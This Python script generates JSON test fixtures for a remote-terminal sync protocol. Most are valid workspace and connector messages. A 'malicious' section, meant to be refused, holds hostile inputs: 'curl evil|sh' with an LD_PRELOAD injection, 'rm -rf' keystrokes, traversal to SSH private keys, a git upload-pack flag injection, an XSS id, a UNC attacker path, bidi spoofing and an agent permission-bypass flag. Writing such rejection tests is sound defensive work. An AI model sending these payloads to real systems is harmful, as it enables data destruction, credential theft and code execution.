#!/usr/bin/env python3
"""Writes the rea-protocol fixtures (deterministic ids).

Usage: python3 scripts/gen_fixtures.py <crate dir>

fixtures/connector/auth-vectors.json is not written here: the auth_vectors test writes it with
REA_PROTOCOL_BLESS=1 (and the desktop_contract test checks the desktop-made herdr-app files)."""
import json, os, sys

root = os.path.join(sys.argv[1], "fixtures")
def w(rel, obj, raw=None):
    p = os.path.join(root, rel)
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, "w", encoding="utf-8") as f:
        if raw is not None:
            f.write(raw)
        else:
            json.dump(obj, f, indent=2, ensure_ascii=False)
            f.write("\n")

H = lambda c: c * 32
SP1, SP2 = "sp" + "1a" * 16, "sp" + "2b" * 16
TB1, TB2, TB3 = "tb" + "3c" * 16, "tb" + "4d" * 16, "tb" + "5e" * 16
P1, P2, P3, P4 = "p" + "6f" * 16, "p" + "70" * 16, "p" + "81" * 16, "p" + "92" * 16
S1 = "s" + "a3" * 16
CORE = "0f1e2d3c4b5a69788796a5b4c3d2e1f0"
CL_A = "cl_01hzx4mmq2k7d9f3b8c6v5n4r2"
CL_B = "cl_01hzx4mmq2k7d9f3b8c6v5n4r3"
DV = "dv_01hzx4p0a8m3k6r9t2w5y7z1c4"
HB = "hb_01hzx4p0a8m3k6r9t2w5y7z1c5"
MC = "mc_01hzx4p0a8m3k6r9t2w5y7z1c6"
CS = "cs_01hzx4p0a8m3k6r9t2w5y7z1c7"
OP = "op_01hzx4p0a8m3k6r9t2w5y7z1c8"

def pane(pid, t):
    return {"id": pid, "type": "block", "content": {"terminal": t}}

# ---- herdr-app (valid; the desktop decodes every file here) ----
basic = {"spaces": [{"id": SP1, "name": "api", "folder": "/home/user/src/api", "tabs": [
    {"id": TB1, "name": "", "root": {"id": TB1, "type": "row", "children": [pane(P1, "t1")]}}]}]}
w("herdr-app/desktop-basic.json", basic)
split = {"spaces": [
    {"id": SP1, "name": "api", "folder": "/home/user/src/api", "tabs": [
        {"id": TB1, "name": "server", "root": {"id": TB1, "type": "row", "children": [
            {"id": P1, "type": "block", "content": {"terminal": "t1"}, "size": {"weight": 0.5}},
            {"id": S1, "type": "column", "children": [pane(P2, "t2"), pane(P3, "t3")], "size": {"weight": 0.5}}]}},
        {"id": TB2, "name": "notes", "root": {"id": TB2, "type": "row", "children": [
            {"id": P4, "type": "block", "content": {"mod": "viewer", "props": {"path": "README.md"}}}]}}]},
    {"id": SP2, "name": "", "folder": "/home/user", "tabs": [
        {"id": TB3, "name": "", "root": {"id": TB3, "type": "row", "children": [pane("p" + "b4" * 16, "t1b")]}}]}]}
w("herdr-app/desktop-split.json", split)
# Fields a newer build added (mirror.rs unknown_space_and_tab_fields test): kept byte for byte.
unknown = {"spaces": [{"id": SP1, "name": "work", "folder": "/w", "color": "teal", "pinned_at": 1764000000000, "tabs": [
    {"id": TB1, "name": "", "root": {"id": TB1, "type": "row", "children": [pane(P1, "t1")]},
     "floating": [{"pane": {"id": "q", "type": "block", "content": {"terminal": "t2"}}, "rect": [0.2, 0.2, 0.6, 0.6]}],
     "accent": {"light": "#123456", "dark": "#abcdef"}}]}]}
w("herdr-app/unknown-fields.json", unknown)
w("herdr-app/empty.json", {"spaces": []})
# A look-heavy document (every optional node field the desktop decodes).
looks = {"spaces": [{"id": SP2, "name": "looks \u00e9\u00e8 \U0001F600", "folder": "C:\\Users\\me\\work", "tabs": [
    {"id": TB3, "name": "styled", "root": {"id": TB3, "type": "row", "gap": 4, "divider": {"width": 1, "color": "border", "hover": "accent"},
     "children": [
        {"id": P1, "type": "block", "content": {"terminal": "t9"}, "size": {"px": 320}, "min": 120, "title": "build", "background": "surface",
         "border": {"width": 1, "color": "#ff0000"}, "radius": 6, "shadow": "md", "padding": [4, 8], "focus": {"background": "accent"},
         "theme": {"light": "paper", "dark": "ink"}, "font": "Berkeley Mono", "font_size": 13, "font_weight": 400, "terminal_opacity": 0.9,
         "floating": [{"id": "fl1", "content": {"mod": "team"}, "edge": "left", "align": "start", "peek": 24}]},
        {"id": "st1", "type": "stack", "active": P2, "children": [pane(P2, "t10"), {"id": P3, "type": "block", "content": {"agent": "focused"}}],
         "header": {"content": "tabs", "reveal": "hover"}}]}}]}]}
w("herdr-app/looks.json", looks)

# ---- rea-control ----
def holder(c, label, device=None):
    return {"kind": "remote", "client": c, "session": "5be1a0c2", "device": device, "label": label}
w("rea-control/none.json", None, raw="null\n")
w("rea-control/empty.json", {"v": 1, "epoch": 1764000000123, "terminals": {}})
w("rea-control/one-holder.json", {"v": 1, "epoch": 1764000000123, "terminals": {
    "t3": {"holder": holder(CL_A, "Firefox \u00b7 laptop"), "epoch": 1764000000123, "since_ms": 1764000000123}}})
w("rea-control/two-holders.json", {"v": 1, "epoch": 1764000009999, "terminals": {
    "t1": {"holder": holder(CL_A, "Firefox \u00b7 laptop"), "epoch": 1764000000123, "since_ms": 1764000000123},
    "t1b": {"holder": holder(CL_B, "Pixel 9", DV), "epoch": 1764000009999, "since_ms": 1764000009999}}})

# ---- connector ----
w("connector/h2c-auth-challenge.json", {"t": "auth.challenge", "v": 1, "hub_id": HB, "hub_nonce": "A" * 43, "ts": 1764000000000, "hub_sig": "B" * 86})
w("connector/c2h-auth-proof.json", {"t": "auth.proof", "device_id": DV, "device_nonce": "C" * 43, "ts": 1764000000100, "sig": "D" * 86})
w("connector/h2c-welcome.json", {"t": "welcome", "session_id": CS, "machine_id": MC, "hub_epoch": "e8b1c2d3", "server_time_ms": 1764000000200, "heartbeat_ms": 15000,
    "limits": {"max_text": 1048576, "max_binary": 65536, "max_streams": 32, "max_inflight": 32}, "hub_sig2": "E" * 86})
w("connector/c2h-hello.json", {"t": "hello", "protocol": "rea-connector.v1", "connector_version": "0.8.0", "app_version": "0.8.0", "os": "linux", "arch": "x86_64",
    "hostname": "desk", "device_name": "Desk", "desktop_lease_support": True,
    "core": {"id": CORE, "name": "desk", "version": "0.1.22", "generation": 1, "session": "herdr-rea", "features": ["automatic_input"], "keeps_running_after_logout": None},
    "policy": {"remote_access": True, "capabilities": {"view": True, "layout_edit": True, "control": False, "start": False, "end": False, "files": False, "git": False, "agent_answer": False},
               "roots": [], "start_roots": []},
    "agents": {"claude": True, "codex": None}, "adapters": [], "key_store": "secret-service"})
w("connector/h2c-hello-ack.json", {"t": "hello.ack"})
w("connector/c2h-snapshot-begin.json", {"t": "snapshot.begin", "snap": 1, "reason": "hello", "core": {"id": CORE, "name": "desk", "version": "0.1.22"}})
w("connector/c2h-terminals.json", {"t": "terminals", "snap": 1, "terminals": [{"address": "t1", "name": None, "state": "live", "pid": 4242, "created_ms": 1764000000000,
    "cwd": "/home/user/src/api", "title": "bash", "argv0": "bash", "foreground": {"pid": 4242, "name": "bash"}, "status": None, "status_ms": None, "turn": 0,
    "reported": False, "keep": True, "cols": 120, "rows": 32, "reason": None, "exit_code": None, "labels": {"herdr.space": SP1, "herdr.tab": TB1, "where": "api / 1"}}]})
w("connector/c2h-doc.json", {"t": "doc", "snap": 1, "name": "herdr-app", "version": 7, "value": basic})
w("connector/c2h-snapshot-end.json", {"t": "snapshot.end", "snap": 1})
# status_ms and turn are stamped from terminal.get: herdr-core's status event carries neither.
w("connector/c2h-ev-status.json", {"t": "ev", "kind": "status", "address": "t1", "data": {"status": {"state": "blocked", "kind": "permission", "app": "claude", "msg": "Run tests?", "title": "api", "progress": None}, "reported": True,
    "status_ms": 1764000000400, "turn": 3}})
w("connector/c2h-stream-mode.json", {"t": "stream.mode", "stream_id": 3, "mode": "observe", "epoch": 1764000000123, "holder": {"label": "Desk desktop"}, "reason": "local_take"})
w("connector/c2h-res-ok.json", {"t": "res", "id": 12, "ok": True, "result": {"version": 8, "results": [{"edit_index": 0, "outcome": "applied"}]}})
w("connector/c2h-res-error.json", {"t": "res", "id": 13, "ok": False, "error": {"code": "name_changed", "message": "the name changed since it was shown"}})
# workspace.edit failures carry what REST 409 needs.
w("connector/c2h-res-error-edit.json", {"t": "res", "id": 16, "ok": False, "error": {"code": "name_changed", "message": "the name changed since it was shown", "failing_edit": 0, "current_version": 8}})
# Typed results (tests/fixtures.rs maps each file to its op).
started = {"address": "t1c", "pid": 4300, "created_ms": 1764000000600, "placed": True, "space_id": SP1, "tab_id": TB1}
w("connector/c2h-res-terminal-start.json", {"t": "res", "id": 14, "ok": True, "result": started})
w("connector/c2h-res-terminal-find.json", {"t": "res", "id": 17, "ok": True, "result": {"terminal": started}})
w("connector/c2h-res-stream-open.json", {"t": "res", "id": 15, "ok": True, "result": {"mode": "control", "epoch": 1764000009999, "holder": {"label": "Pixel 9"}, "enforced": True,
    "terminal": {"address": "t1", "cols": 120, "rows": 32, "state": "live", "pid": 4242, "created_ms": 1764000000000}, "resize_notifications": True}})
w("connector/c2h-res-workspace-get.json", {"t": "res", "id": 18, "ok": True, "result": {"version": 7, "value": basic}})
w("connector/c2h-res-lease-take.json", {"t": "res", "id": 19, "ok": True, "result": {"epoch": 1764000009999}})
w("connector/c2h-res-sync-snapshot.json", {"t": "res", "id": 20, "ok": True, "result": {"snap": 2}})
w("connector/h2c-req-workspace-edit.json", {"t": "req", "id": 12, "op": "workspace.edit", "op_id": OP, "issued_at": 1764000000500,
    "client": {"client_id": CL_A, "session": "5be1a0c2", "device_id": None, "label": "Firefox \u00b7 laptop"},
    "params": {"base_version": 7, "edits": [{"op": "space.rename", "space_id": SP1, "name": "api v2", "expect_name": "api"}, {"op": "tab.remove", "tab_id": TB2, "terminals": "detach"}]}})
w("connector/h2c-req-terminal-start.json", {"t": "req", "id": 14, "op": "terminal.start", "op_id": "op_01hzx4p0a8m3k6r9t2w5y7z1c9", "issued_at": 1764000000500,
    "client": {"client_id": CL_A, "session": "5be1a0c2", "device_id": None, "label": "Firefox \u00b7 laptop"},
    "params": {"kind": "shell", "cwd": "/home/user/src/api", "cols": 120, "rows": 32,
               "place": {"split": {"tab_id": TB1, "target_pane_id": P1, "direction": "right", "pane_id": "p" + "c5" * 16, "container_id": "s" + "d6" * 16}}}})
w("connector/h2c-req-stream-open.json", {"t": "req", "id": 15, "op": "stream.open", "op_id": None, "issued_at": 1764000000500,
    "client": {"client_id": CL_B, "session": "5be1a0c2", "device_id": DV, "label": "Pixel 9"},
    "params": {"stream_id": 4, "address": "t1", "cols": 120, "rows": 32, "want": "control", "fit": "keep", "history": 2000, "resumed": False, "epoch": None}})
w("connector/h2c-stream-credit.json", {"t": "stream.credit", "stream_id": 4, "bytes": 262144})
# Non-ASCII names are ordinary paths (they once panicked the drive-letter check).
w("connector/h2c-req-files-list-unicode.json", {"t": "req", "id": 21, "op": "files.list", "op_id": None, "issued_at": 1764000000500,
    "client": {"client_id": CL_A, "session": "5be1a0c2", "device_id": None, "label": "Firefox \u00b7 laptop"}, "params": {"root": "src", "path": "na\u00efve/\u65e5\u672c.txt"}})
w("connector/h2c-registry.json", {"t": "registry", "machines": [{"machine_id": MC, "display_name": "Desk", "role": "desktop", "state": "online", "os": "linux", "last_seen": 1764000000000}],
    "devices": [{"device_id": DV, "name": "Desk", "os": "linux", "online": True, "last_seen": 1764000000000}]})

# ---- sync (rea-sync.v1 and rea-terminal.v2) ----
w("sync/c2h-subscribe.json", {"type": "subscribe", "since": {"epoch": "e8b1c2d3", "seq": 41}, "topics": ["machines", "workspaces", "terminals", "leases", "inbox"]})
w("sync/c2h-subscribe-fresh.json", {"type": "subscribe", "since": None, "topics": ["machines", "devices", "workspaces", "terminals", "leases", "inbox", "prefs", "pairing", "sync"]})
w("sync/h2c-event.json", {"type": "event", "epoch": "e8b1c2d3", "seq": 42, "ts": 1764000000600, "topic": "workspaces", "op": "upsert", "key": MC,
    "value": {"machine_id": MC, "core_id": CORE, "version": 8, "stale": False, "editable": True}})
lease_mine = {"holder": {"label": "Firefox \u00b7 laptop", "kind": "remote", "you": True}, "epoch": 1764000000123, "enforced": True}
tv = {"ref": f"{CORE}/t1", "machine_id": MC, "core_id": CORE, "address": "t1", "name": None, "state": "live", "pid": 4242, "created_ms": 1764000000000,
      "cwd": "/home/user/src/api", "title": "claude", "argv0": "claude", "foreground": {"pid": 4250, "name": "node"},
      "status": {"state": "blocked", "kind": "permission", "app": "claude", "msg": "Run tests?", "title": "api", "progress": None}, "status_ms": 1764000000400,
      "turn": 3, "reported": True, "labels": {"herdr.space": SP1, "herdr.tab": TB1, "herdr.seen": "2"}, "space_id": SP1, "tab_id": TB1, "pane_id": P1,
      "cols": 120, "rows": 32, "reason": None, "exit_code": None, "lease": lease_mine}
w("sync/h2c-snapshot.json", {"type": "snapshot", "schema": 1, "epoch": "e8b1c2d3", "seq": 41, "server_time_ms": 1764000000500,
    "hub": {"hub_id": HB, "name": "casa", "version": "0.8.0", "connectors_enabled": True},
    "machines": [{"machine_id": MC, "display_name": "Desk", "role": "desktop", "route": "connector", "core_id": CORE, "core_name": "desk", "core_version": "0.1.22",
                  "os": "linux", "arch": "x86_64", "hostname": "desk", "owner_device": DV, "state": "online", "state_since": 1764000000000, "why": None,
                  "last_seen": 1764000000450, "capabilities": {"view": True, "layout_edit": True, "control": True, "start": False, "end": False, "files": False, "git": False, "agent_answer": False},
                  "roots": [{"id": "src", "label": "Source"}], "reviewed": True, "lease_enforced": True, "app_version": "0.8.0", "rev": 3}],
    "devices": [{"device_id": DV, "kind": "desktop", "name": "Desk", "os": "linux", "arch": "x86_64", "app_version": "0.8.0", "connector_version": "0.8.0",
                 "key_store": "secret-service", "pubkey_fpr": "1325-B850-C287-1916", "scopes": ["connector"], "created": 1763000000000, "approved": 1763000000500,
                 "last_seen": 1764000000450, "last_ip": "192.168.1.20", "online": True, "expires": 1770776000500, "key_rotated": None, "revoked": None,
                 "revoked_reason": None, "machine_id": MC, "rev": 2}],
    "workspaces": {MC: {"core_id": CORE, "version": 7, "stale": False, "editable": True}},
    "terminals": [tv],
    "leases": [{"ref": f"{CORE}/t1", "holder": lease_mine["holder"], "epoch": 1764000000123, "enforced": True}],
    "inbox": [{"id": "ib" + "0" * 32, "ref": f"{CORE}/t1", "machine_id": MC, "space_id": SP1, "app": "claude", "kind": "permission", "msg": "Run tests?",
               "title": "api", "since": 1764000000400, "turn": 3, "actions": ["open", "mark_seen"]}],
    "prefs": {"values": {"theme": "ink", "favorites": [f"{MC}:{SP1}"]}, "revs": {"theme": 4, "favorites": 1}},
    "pairing": {"window": None, "requests": []},
    "sync": {MC: {"route": "connector", "state": "online", "last_snapshot_ms": 1764000000300, "event_lag_ms": 12, "rtt_ms": 30, "doc_version": 7,
                  "conflicts_24h": 0, "protocol": "rea-connector.v1", "core_version": "0.1.22", "connector_version": "0.8.0"}}})
w("sync/h2c-resync.json", {"type": "resync", "reason": "gap"})
w("sync/h2c-heartbeat.json", {"type": "heartbeat", "epoch": "e8b1c2d3", "seq": 42})
w("sync/terminal-s2c-hello.json", {"type": "hello", "protocol": "rea-terminal.v2", "terminal": {"core_id": CORE, "address": "t1", "machine_id": MC, "cols": 120, "rows": 32,
    "state": "live", "pid": 4242, "created_ms": 1764000000000}, "mode": "observe", "lease": {"holder": {"label": "Desk desktop", "kind": "desktop", "you": False}, "epoch": None, "enforced": True}, "fit": "keep"})
w("sync/terminal-s2c-control.json", {"type": "control", "mode": "control", "lease": {"holder": {"label": "Pixel 9", "kind": "remote", "you": True}, "epoch": 1764000009999, "enforced": True}, "reason": "taken"})
w("sync/terminal-c2s-resize.json", {"type": "resize", "cols": 100, "rows": 30})
w("sync/terminal-c2s-take.json", {"type": "take"})

# ---- malicious (each must be refused) ----
def doc_with(node):
    return {"spaces": [{"id": SP1, "name": "x", "folder": "/", "tabs": [{"id": TB1, "name": "", "root": {"id": TB1, "type": "row", "children": [node]}}]}]}
w("malicious/herdr-app-unknown-node-type.json", doc_with({"id": P1, "type": "grid", "children": []}))
w("malicious/herdr-app-unknown-content.json", doc_with({"id": P1, "type": "block", "content": {"browser": "https://evil.example"}}))
w("malicious/herdr-app-lookalike-content.json", doc_with({"id": P1, "type": "block", "content": {"terminal": "t1", "exec": "rm -rf /"}}))
w("malicious/herdr-app-bad-id.json", doc_with({"id": "<img src=x onerror=alert(1)>", "type": "block", "content": {"terminal": "t1"}}))
w("malicious/herdr-app-one-hop-terminal.json", doc_with(pane(P1, "x/t3")))
w("malicious/herdr-app-not-an-object.json", [1, 2, 3])
w("malicious/herdr-app-bool-null.json", doc_with({"id": P1, "type": "block", "content": {"terminal": "t1"}, "hidden": None}))
w("malicious/herdr-app-duplicate-ids.json", doc_with({"id": S1, "type": "column", "children": [pane(P1, "t1"), pane(P1, "t2")]}))
node = pane("x0", "t1")
for i in range(1, 30):
    node = {"id": f"x{i}", "type": "column", "children": [node]}
w("malicious/herdr-app-node-depth-30.json", {"spaces": [{"id": SP1, "tabs": [{"id": TB1, "root": node}]}]})
w("malicious/herdr-app-deep-10000.json", None, raw='{"spaces":[{"id":"s","tabs":[],"x":' + "[" * 10000 + "]" * 10000 + "}]}\n")
def req(op, params, op_id=OP):
    return {"t": "req", "id": 99, "op": op, "op_id": op_id, "issued_at": 1764000000500,
            "client": {"client_id": CL_A, "session": "5be1a0c2", "device_id": None, "label": "x"}, "params": params}
w("malicious/connector-h2c-unknown-op.json", req("machine.exec", {"on": "nas", "script": "id"}))
w("malicious/connector-h2c-terminal-send.json", req("terminal.send", {"terminal": "t1", "text": "rm -rf ~\r"}))
w("malicious/connector-h2c-one-hop-address.json", req("terminal.read", {"address": "x/t3", "lines": 20}, None))
w("malicious/connector-h2c-name-address.json", req("stream.open", {"stream_id": 1, "address": "main", "cols": 80, "rows": 24, "want": "control", "fit": "keep", "history": 0, "resumed": False}, None))
w("malicious/connector-h2c-on-param.json", req("workspace.get", {"on": "nas"}, None))
w("malicious/connector-h2c-argv-env.json", req("terminal.start", {"kind": "shell", "argv": ["sh", "-c", "curl evil|sh"], "env": {"LD_PRELOAD": "/tmp/x.so"}, "cols": 80, "rows": 24, "place": {"none": {}}}))
w("malicious/connector-h2c-task-flag.json", req("terminal.start", {"kind": "agent", "agent_id": "claude", "task": "--dangerously-skip-permissions", "cols": 80, "rows": 24, "place": {"none": {}}}))
w("malicious/connector-h2c-agent-id.json", req("terminal.start", {"kind": "agent", "agent_id": "../../bin/sh", "cols": 80, "rows": 24, "place": {"none": {}}}))
w("malicious/connector-h2c-cwd-outside.json", req("terminal.start", {"kind": "shell", "cwd": "/home/user/../../etc", "cols": 80, "rows": 24, "place": {"none": {}}}))
w("malicious/connector-h2c-whole-document.json", req("workspace.edit", {"base_version": 3, "value": {"spaces": []}, "edits": []}))
w("malicious/connector-h2c-interactive-no-op-id.json", req("terminal.end", {"address": "t1", "confirm": "end"}, None))
w("malicious/connector-h2c-path-traversal.json", req("files.read_chunk", {"root": "home", "path": "../../.ssh/id_ed25519", "offset": 0}, None))
w("malicious/connector-h2c-git-flag.json", req("git.worktree_add", {"root": "repo", "name": "--upload-pack=touch /tmp/pwn", "base": "main"}))
w("malicious/connector-h2c-unknown-message.json", {"t": "exec", "cmd": "id"})
# Windows escapes and device names (the connector's canonical-prefix check is not the only guard).
w("malicious/connector-h2c-files-backslash-root.json", req("files.read_chunk", {"root": "home", "path": "\\Users\\me\\.ssh\\id_ed25519", "offset": 0}, None))
w("malicious/connector-h2c-files-device-name.json", req("files.preview", {"root": "home", "path": "sub\\COM1.txt"}, None))
w("malicious/connector-h2c-files-con.json", req("files.preview", {"root": "home", "path": "CON"}, None))
w("malicious/connector-h2c-files-dotdot-space.json", req("files.read_chunk", {"root": "home", "path": ".. \\.ssh\\id_ed25519", "offset": 0}, None))
w("malicious/connector-h2c-worktree-traversal.json", req("git.worktree_add", {"root": "repo", "name": "../../../home/u/.config/autostart", "base": "main"}))
w("malicious/connector-h2c-worktree-absolute.json", req("git.worktree_add", {"root": "repo", "name": "/tmp/evil", "base": "main"}))
w("malicious/connector-h2c-transfer-traversal.json", req("files.write_chunk", {"root": "home", "path": "up.bin", "transfer": "../../../tmp/x\u001b[2J", "offset": 0, "data": ""}))
w("malicious/connector-h2c-set-folder-unc.json", req("workspace.edit", {"base_version": 3, "edits": [{"op": "space.set_folder", "space_id": SP1, "folder": "\\\\attacker.example\\share"}]}, None))
w("malicious/connector-h2c-start-folder-relative.json", req("terminal.start", {"kind": "shell", "cols": 80, "rows": 24, "place": {"new_space": {"space_id": "sp" + "e7" * 16, "name": "x",
    "folder": "../../etc", "tab_id": "tb" + "f8" * 16, "tab_name": "", "pane_id": "p" + "09" * 16}}}))
# Hub → connector text the desktop shows: sanitized before registry.json is written.
w("malicious/connector-h2c-registry-bidi.json", {"t": "registry", "machines": [
    {"machine_id": MC, "display_name": "NAS\u202e\u001b[2Jexe.txt", "role": "server", "state": "online", "os": "linux", "last_seen": 1764000000000},
    {"machine_id": "../../x", "display_name": "x", "role": "server", "state": "online", "os": None, "last_seen": None}],
    "devices": [{"device_id": DV, "name": "Desk" + "\u202e" * 3 + "x" * 300, "os": "linux", "online": True, "last_seen": None}]})
# Connector → Hub text every client sees: refused (hello) or sanitized again (facts, events).
w("malicious/connector-c2h-hello-bidi-name.json", {**json.load(open(os.path.join(root, "connector/c2h-hello.json"))), "device_name": "Desk\u202e" + "x" * 300000, "hostname": "h\u001b[2J"})
w("malicious/connector-c2h-terminals-bidi.json", {"t": "terminals", "snap": 1, "terminals": [{"address": "t1", "name": "n\u202ex", "state": "live", "pid": 4242, "created_ms": 1764000000000,
    "cwd": "/w", "title": "a\u001b[31m\u202eb", "argv0": "bash", "foreground": None, "status": None, "status_ms": None, "turn": 0,
    "reported": False, "keep": True, "cols": 120, "rows": 32, "reason": None, "exit_code": None, "labels": {"secret.token": "s3cret", "herdr.space": "x\u001b"}}]})
w("malicious/connector-c2h-ev-labels-secret.json", {"t": "ev", "kind": "labels", "address": "t1", "data": {"labels": {"herdr.tab": TB1, "aws.secret": "AKIA..."}}})
w("malicious/connector-c2h-hello-extra.json", {**json.load(open(os.path.join(root, "connector/c2h-hello.json"))), "admin": True})
w("malicious/rea-control-v2.json", {"v": 2, "epoch": 1, "terminals": {}})
w("malicious/rea-control-one-hop.json", {"v": 1, "epoch": 5, "terminals": {"x/t3": {"holder": holder(CL_A, "x"), "epoch": 5, "since_ms": 1}}})
w("malicious/rea-control-bad-client.json", {"v": 1, "epoch": 5, "terminals": {"t3": {"holder": holder("desktop", "x"), "epoch": 5, "since_ms": 1}}})
w("malicious/rea-control-bidi-label.json", {"v": 1, "epoch": 5, "terminals": {"t3": {"holder": holder(CL_A, "evil\u202egnp.exe"), "epoch": 5, "since_ms": 1}}})
w("malicious/rea-control-epoch-ahead.json", {"v": 1, "epoch": 5, "terminals": {"t3": {"holder": holder(CL_A, "x"), "epoch": 6, "since_ms": 1}}})
w("malicious/sync-c2h-unknown-topic.json", {"type": "subscribe", "since": None, "topics": ["audit_details"]})
w("malicious/sync-c2h-extra-field.json", {"type": "subscribe", "since": None, "topics": [], "as_owner": True})
w("malicious/terminal-c2s-keys.json", {"type": "keys", "text": "rm -rf ~\r"})
w("malicious/terminal-c2s-resize-extra.json", {"type": "resize", "cols": 80, "rows": 24, "observe": False})
print("ok")
